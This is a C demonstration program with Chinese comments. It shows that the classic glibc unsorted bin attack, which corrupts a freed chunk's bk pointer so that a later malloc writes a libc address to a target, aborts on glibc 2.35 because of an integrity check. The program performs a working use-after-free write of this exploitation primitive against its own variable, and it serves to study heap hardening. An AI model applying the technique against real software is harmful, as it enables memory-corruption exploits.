/*
 * unsorted_bin_attack_blocked.c —— 对照实验：验证 glibc 2.35 中经典 unsorted bin attack 已被拦截
 *
 * 背景：
 *   unsorted bin attack 的经典写法是：把 unsorted bin 中某个 chunk 的 bk 篡改为
 *   target - 0x10，之后 malloc 把该 chunk 从 unsorted bin 摘除时执行
 *       bck = victim->bk;  unsorted_chunks(av)->bk = bck;  bck->fd = unsorted_chunks(av);
 *   从而把 unsorted bin 头（libc 地址，一个大数）写到 target。
 *
 *   glibc 2.29 起在该路径上加入了 unsorted bin 双向链表完整性检查，2.35 中形如：
 *       if (__glibc_unlikely (bck->fd != victim)
 *           || __glibc_unlikely (victim->fd != unsorted_chunks (av)))
 *         malloc_printerr ("malloc(): unsorted double linked list corrupted");
 *   于是这种“大数写”在 2.35 上会直接 abort（本程序实测信息即上面这条）。
 *
 * 本程序用来对比说明：2B 选择 large bin attack 而不是 unsorted bin attack，
 * 是因为后者的常规路径在 glibc 2.35 上已被这条检查封死（预期进程 abort）。
 *
 * 编译：gcc -g -O0 -Wno-unused-result -o unsorted_bin_attack_blocked unsorted_bin_attack_blocked.c
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

static size_t target = 0;

int main(void)
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    printf("=====================================================================\n");
    printf(" 对照实验：glibc 2.35 下 unsorted bin attack 是否仍可用\n");
    printf("=====================================================================\n");
    printf("[target] &target = %p, target = %lu\n\n", (void *)&target,
           (unsigned long)target);

    printf("[1] p1 = malloc(0x418)   /* chunk 0x420 > tcache 上限，free 后进 unsorted bin */\n");
    size_t *p1 = malloc(0x418);
    printf("[1] guard = malloc(0x18)\n");
    malloc(0x18);

    printf("[2] free(p1)\n");
    free(p1);
    printf("[*] free 后 p1->fd = %p, p1->bk = %p（指向 unsorted bin 头，libc）\n\n",
           (void *)p1[0], (void *)p1[1]);

    /* UAF：把 p1->bk 篡改为 target - 0x10（bk 在用户数据偏移 0x8 处） */
    printf("[3] 篡改 p1->bk = &target - 0x10 = %p\n", (void *)((char *)&target - 0x10));
    p1[1] = (size_t)((char *)&target - 0x10);

    printf("[4] malloc(0x438) 触发 unsorted bin 整理：预期在摘除 p1 时被\n");
    printf("    \"malloc(): unsorted double linked list corrupted\" 检查拦下并 abort\n\n");
    fflush(stdout);
    size_t *p2 = malloc(0x438);
    (void)p2;

    /* 旧版 glibc（< 2.29）才会执行到这里：target 被写成 unsorted bin 头地址 */
    printf("[-] 没有触发检查！target = 0x%lx (%lu)，unsorted bin attack 可用\n",
           (unsigned long)target, (unsigned long)target);
    return 0;
}
